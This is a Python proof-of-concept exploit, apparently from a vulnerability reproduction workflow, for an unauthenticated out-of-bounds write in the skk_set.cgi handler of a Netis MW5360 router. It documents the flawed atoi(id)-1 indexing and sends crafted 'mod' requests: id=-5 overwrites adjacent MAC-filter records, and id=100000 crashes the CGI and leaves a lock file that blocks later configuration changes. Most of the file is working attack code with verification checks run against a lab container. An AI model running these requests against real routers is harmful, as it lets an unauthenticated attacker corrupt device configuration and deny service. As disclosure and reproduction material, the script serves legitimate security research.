#!/usr/bin/env python3
"""VULN-mw5360-50 - Netis Systems MW5360 V1.0.1.7563 unauthenticated out-of-bounds
MIB write / crash via the skk_set.cgi list-record `id` form value
(CWE-787 / CWE-129).

Vendor /bin/netis.cgi (MIPS32-LE).  POST /cgi-bin/skk_set.cgi ->
skk_set (0x419790) -> loop_set (0x4193b4), which walks the 20-byte-entry
CGI_SET_FUNC_MAP at 0x43b2a0.  A request that carries a setter field name
selects that entry.  The list entries of the setter map (urlFilterList,
macFilterList, ...) have all four callbacks zero, so loop_set falls through
to setTblList (0x41653c) -> loop_setTbl (0x41552c) with the global mib_table
(0x43d5d8) and pMib = *(u32*)0x43b8e0.

loop_setTbl's list branch (descriptor type >= 0x12, at 0x4155e8..0x4159ac)
dispatches on the value of the list form field:

    strcmp(value, "add")     0x415624
    strcmp(value, "mod")     0x4158c4    (string 0x427a7c)
    strcmp(value, "del")     0x4159c0    (string 0x427a84)
    strcmp(value, "del_all") 0x415d6c

For "mod" it reads the record selector form field `id` (0x427a80) and does:

    idx    = atoi(id) - 1                                   0x415908..0x41591c
    target = pMib + desc.offset + desc.stride * idx          0x415974..0x415990
    loop_setTbl(params, record, desc->subdesc, target)       0x4159a4

There is NO range check against the list count (the "add" branch checks
count < desc.size/desc.stride at 0x41568c, "mod" does not).  The same
unchecked atoi(id)-1 offset computation is used by the "del" branch
(0x415b80..0x415b94).

Consequence (all unauthenticated, no Cookie):
  * `urlFilterList=mod&id=-5&...` computes idx=-6 and writes the supplied
    list sub-fields past the start of urlFilterList (MIB offset 0x3119,
    stride 0xa7) into the adjacent macFilterList records (MIB offset 0x2cde,
    stride 0x2d).  With comment=base64('QQQQQQQQ') (0x51 bytes) skk_get.cgi
    reads back macFilterList[1].macAddr = "00:11:22:51:51:51",
    macFilterList[1].day = "20817" (0x5151) and a changed `time`, while the
    one real urlFilterList record is untouched.
  * `urlFilterList=mod&id=100000&...` computes idx=99999, the descriptor
    offset arithmetic lands outside the MIB mapping -> SIGSEGV.  The binary's
    segv_handler (0x407190) writes "./skk_set.cgi(segv_handler+0x40)[0x4071d0]"
    to /var/log/boa.log, the CGI dies (HTTP 200, empty body), leaves
    /var/tmp/lock_all.lock behind and every later skk_set.cgi request returns
    ["LOCK"].  boa keeps serving /login.html.

Checks (all must hold for PASS):
  1. baseline: boa.log has no segv_handler line, no lock_all.lock;
  2. no session: skk_get routerState login_flag=0 (no Cookie sent);
  3. baseline: macFilterNum=0, urlFilterNum=0;
  4. control setup: write 2 macFilterList entries and 1 urlFilterList entry
     via the normal add path -> ["SUCCESS"]; skk_get shows macFilterNum=2,
     macFilterList[1].macAddr "00:11:22:33:44:66", urlFilterList[0].url YWJj;
  5. control (in-range mod): urlFilterList=mod&id=1&comment=base64('ok2') ->
     ["SUCCESS"], urlFilterList[0].comment becomes b2sy and macFilterList is
     unchanged, no segv;
  6. trigger A (OOB write): urlFilterList=mod&id=-5 & comment/day/time/url ->
     ["SUCCESS"] and skk_get now reads macFilterList[1].macAddr
     "00:11:22:51:51:51" and day "20817" (0x5151 = the 'Q' bytes) while the
     urlFilterList record is unchanged -> the write ran before the
     urlFilterList record array;
  7. trigger B (crash): urlFilterList=mod&id=100000 -> HTTP 200 empty body,
     boa.log gains the skk_set.cgi segv_handler line;
  8. trigger B: /var/tmp/lock_all.lock exists and the next skk_set.cgi request
     returns ["LOCK"];
  9. boa still serves GET /login.html -> 200.

Observation inside the lab container uses `docker exec` (the image publishes
only 80/tcp); that is a lab helper, documented in the report.

Usage:
    python3 poc/vuln-mw5360-50-oobw-loopsettbl-list-id.py --target http://127.0.0.1:56459
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-50-oobw-loopsettbl-list-id.py --target 127.0.0.1 --port 56459
"""
import argparse
import base64
import json
import os
import re
import subprocess
import sys
import time
import traceback
import urllib.error
import urllib.parse
import urllib.request

SKKSET = "/cgi-bin/skk_set.cgi"
STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
SEGV_MARK = "skk_set.cgi(segv_handler"
LOCK_FILE = "/var/tmp/lock_all.lock"

BAD_ID = "-5"          # atoi(-5)-1 = -6 : 6 urlFilterList records before offset 0x3119
CRASH_ID = "100000"    # atoi-1 = 99999 : descriptor arithmetic outside the MIB map

B64_OK = base64.b64encode(b"ok").decode()
B64_OK2 = base64.b64encode(b"ok2").decode()
B64_ABC = base64.b64encode(b"abc").decode()
B64_Q = base64.b64encode(b"QQQQQQQQ").decode()     # 0x51 * 8
B64_W = base64.b64encode(b"WWWWWWWW").decode()     # 0x57 * 8
B64_M1 = base64.b64encode(b"m1").decode()
B64_M2 = base64.b64encode(b"m2").decode()

MAC1 = "00:11:22:33:44:55"
MAC2 = "00:11:22:33:44:66"
MAC_OOB = "00:11:22:51:51:51"


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=10):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, f"<request failed: {e}>"


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: find the docker container whose published port is `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, f"docker ps failed: {e}"
    for line in r.stdout.splitlines():
        if f":{port}->" in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, text=True, timeout=15)
        return r.returncode, (r.stdout or "") + (r.stderr or "")
    except Exception as e:
        return 1, f"docker exec failed: {e}"


def segv_count(container):
    _, out = dexe(container, "grep -c segv_handler /var/log/boa.log 2>/dev/null || true")
    for line in out.splitlines():
        line = line.strip()
        if line.isdigit():
            return int(line)
    return 0


def log_tail(container, n=2):
    _, out = dexe(container, "tail -%d /var/log/boa.log 2>/dev/null" % n)
    return " | ".join(l.strip() for l in out.strip().splitlines())


def lock_exists(container):
    _, out = dexe(container, f"test -e {LOCK_FILE} && echo YES || echo NO")
    return "YES" in out


def skk_set(base, fields, timeout=10):
    data = urllib.parse.urlencode(fields).encode()
    return http_request(f"{base}{SKKSET}", method="POST",
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                        data=data, timeout=timeout)


def field_value(body, name):
    m = re.search(r'"%s"\s*:\s*"([^"]*)"' % re.escape(name), body)
    return m.group(1) if m else None


def list_text(body, name):
    m = re.search(r'"%s":\[(.*?)\],' % re.escape(name), body)
    return m.group(1) if m else None


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print(f"REPRO_VERDICT: {verdict} {evidence}")
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None, help="lab docker container name (auto-detected)")
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = f"http://{host}:{port}"
    print(f"target={base} nonce={nonce() or '-'}")

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print(f"[FAIL] find container for port {port}: {why}")
            finish("UNVERIFIED", f"cannot locate lab container publishing port {port}: {why}")
    print(f"container={container}")

    checks = Checks()

    # --- 1. baseline ---------------------------------------------------------
    n0 = segv_count(container)
    l0 = lock_exists(container)
    checks.add("baseline: boa.log has no segv_handler line and no lock_all.lock",
               n0 == 0 and not l0, f"segv_count={n0} lock={l0}")

    st, body = http_request(f"{base}{STATE_QUERY}")
    m = re.search(r'"login_flag"\s*:\s*"([^"]+)"', body)
    lf = m.group(1) if m else "?"
    checks.add("unauthenticated: routerState login_flag=0 (no Cookie sent)",
               st == 200 and lf == "0", f"HTTP {st} login_flag={lf}")

    checks.add("baseline: macFilterNum=0 and urlFilterNum=0 (fresh MIB)",
               field_value(body, "macFilterNum") == "0" and field_value(body, "urlFilterNum") == "0",
               f"macFilterNum={field_value(body, 'macFilterNum')} urlFilterNum={field_value(body, 'urlFilterNum')}")

    # --- 2. control setup: two macFilterList records + one urlFilterList record
    made = True
    st, r = skk_set(base, {"mode_name": "skk_set", "app": "mac_filter", "wl_link": "0",
                           "macFilterList": "add", "macFilterList_set": "add",
                           "comment": B64_M1, "rule": "0", "day": "1,2,3,4,5,6,7",
                           "time": "0,0,23,59", "macAddr": MAC1})
    made = made and st == 200 and '"SUCCESS"' in r
    st, r = skk_set(base, {"mode_name": "skk_set", "app": "mac_filter", "wl_link": "0",
                           "macFilterList": "add", "macFilterList_set": "add",
                           "comment": B64_M2, "rule": "0", "day": "1,2,3,4,5,6,7",
                           "time": "0,0,23,59", "macAddr": MAC2})
    made = made and st == 200 and '"SUCCESS"' in r
    st, r = skk_set(base, {"mode_name": "skk_set", "app": "url_filter", "wl_link": "0",
                           "urlFilterList": "add", "urlFilterList_set": "add",
                           "url": B64_ABC, "day": "1,2,3,4,5,6,7",
                           "time": "0,0,23,59", "comment": B64_OK})
    made = made and st == 200 and '"SUCCESS"' in r
    checks.add("control setup: add 2 macFilterList + 1 urlFilterList records -> [\"SUCCESS\"]",
               made, f"HTTP {st} body={r[:60]!r}")

    st, body = http_request(f"{base}{STATE_QUERY}")
    mac_list = list_text(body, "macFilterList") or ""
    url_list = list_text(body, "urlFilterList") or ""
    checks.add("control setup: skk_get shows macFilterNum=2, macFilterList[1].macAddr=00:11:22:33:44:66",
               field_value(body, "macFilterNum") == "2" and '"macAddr":"%s"' % MAC2 in mac_list,
               f"macFilterNum={field_value(body, 'macFilterNum')} mac={mac_list[-120:]}")
    checks.add("control setup: skk_get shows urlFilterNum=1, urlFilterList[0].url=YWJj",
               field_value(body, "urlFilterNum") == "1" and '"url":"%s"' % B64_ABC in url_list,
               f"urlFilterNum={field_value(body, 'urlFilterNum')} url={url_list[:160]}")

    # --- 3. control: in-range mod (id=1) ------------------------------------
    st, r = skk_set(base, {"mode_name": "skk_set", "app": "url_filter", "wl_link": "0",
                           "urlFilterList": "mod", "id": "1", "url": B64_ABC,
                           "day": "1,2,3,4,5,6,7", "time": "0,0,23,59", "comment": B64_OK2})
    n1 = segv_count(container)
    st2, body = http_request(f"{base}{STATE_QUERY}")
    url_list = list_text(body, "urlFilterList") or ""
    mac_list = list_text(body, "macFilterList") or ""
    checks.add("control: urlFilterList=mod&id=1 -> [\"SUCCESS\"], no segv",
               st == 200 and '"SUCCESS"' in r and n1 == n0, f"HTTP {st} body={r[:40]!r} segv_count {n0}->{n1}")
    checks.add("control: urlFilterList[0].comment becomes b2sy (base64 of ok2), macFilterList intact",
               '"comment":"%s"' % B64_OK2 in url_list and '"macAddr":"%s"' % MAC2 in mac_list,
               f"url={url_list[:160]} mac={mac_list[-100:]}")

    # --- 4. trigger A: out-of-range negative id -> OOB write into macFilterList
    st, r = skk_set(base, {"mode_name": "skk_set", "app": "url_filter", "wl_link": "0",
                           "urlFilterList": "mod", "id": BAD_ID, "url": B64_W,
                           "day": "1,2,3,4,5,6,7", "time": "0,0,23,59", "comment": B64_Q})
    st2, body = http_request(f"{base}{STATE_QUERY}")
    mac_list = list_text(body, "macFilterList") or ""
    url_list = list_text(body, "urlFilterList") or ""
    n2 = segv_count(container)
    checks.add("trigger A: urlFilterList=mod&id=-5 -> [\"SUCCESS\"], no segv",
               st == 200 and '"SUCCESS"' in r and n2 == n1,
               f"HTTP {st} body={r[:40]!r} segv_count {n1}->{n2}")
    checks.add("trigger A: macFilterList[1].macAddr becomes 00:11:22:51:51:51 (0x51='Q') and day 20817",
               '"macAddr":"%s"' % MAC_OOB in mac_list and '"day":"20817"' in mac_list,
               f"mac={mac_list[-200:]}")
    checks.add("trigger A: urlFilterList record itself unchanged (comment still b2sy, url YWJj) "
               "-> the write went before the urlFilterList array",
               '"comment":"%s"' % B64_OK2 in url_list and '"url":"%s"' % B64_ABC in url_list,
               f"url={url_list[:160]}")

    # --- 5. trigger B: huge id -> crash --------------------------------------
    st, r = skk_set(base, {"mode_name": "skk_set", "app": "url_filter", "wl_link": "0",
                           "urlFilterList": "mod", "id": CRASH_ID, "url": B64_W,
                           "day": "1,2,3,4,5,6,7", "time": "0,0,23,59", "comment": B64_Q})
    checks.add("trigger B: urlFilterList=mod&id=100000 does not return [\"SUCCESS\"] (CGI dies)",
               not (st == 200 and '"SUCCESS"' in r), f"HTTP {st} body={r[:40]!r}")

    time.sleep(0.5)
    n3 = segv_count(container)
    tail = log_tail(container, 6)
    checks.add("trigger B: boa.log gains skk_set.cgi segv_handler line",
               n3 > n2 and SEGV_MARK in tail, f"segv_count {n2}->{n3} tail={tail[:200]}")

    l1 = lock_exists(container)
    checks.add("trigger B: /var/tmp/lock_all.lock left behind by the dead CGI",
               l1, f"lock={l1}")

    st, r = skk_set(base, {"mode_name": "skk_set", "app": "url_filter", "wl_link": "0",
                           "urlFilterList": "mod", "id": "1", "url": B64_ABC,
                           "day": "1,2,3,4,5,6,7", "time": "0,0,23,59", "comment": B64_OK2})
    checks.add("post-crash: next skk_set.cgi request returns [\"LOCK\"]",
               st == 200 and '"LOCK"' in r, f"HTTP {st} body={r[:40]!r}")

    st, _ = http_request(f"{base}/login.html")
    checks.add("boa still serving /login.html (only the CGI dies)", st == 200, f"HTTP {st}")

    if args.json:
        print(json.dumps({"checks": checks.items, "container": container},
                         ensure_ascii=False, indent=2))

    ev = ("unauthenticated POST /cgi-bin/skk_set.cgi urlFilterList=mod&id=-5 wrote past the "
          "urlFilterList array into macFilterList[1] (macAddr 00:11:22:51:51:51, day 20817=0x5151): "
          "loop_setTbl 0x4158b8..0x4159a4 uses atoi(id)-1 without bounds check -> "
          "target=pMib+0x3119+0xa7*(-6)=pMib+0x2d2f == macFilterList[1]+36, "
          "comment@0 type16 writes 8 x 0x51 at offsets 36..43 over macAddr[3..5]/day/time; "
          "id=100000 -> HTTP 200 empty body, boa.log './skk_set.cgi(segv_handler+0x40)[0x4071d0]', "
          "/var/tmp/lock_all.lock left, next skk_set -> [\"LOCK\"]; id=1 control -> [\"SUCCESS\"]; "
          f"login_flag={lf}")
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", f"PoC 异常: {type(e).__name__}: {e}")
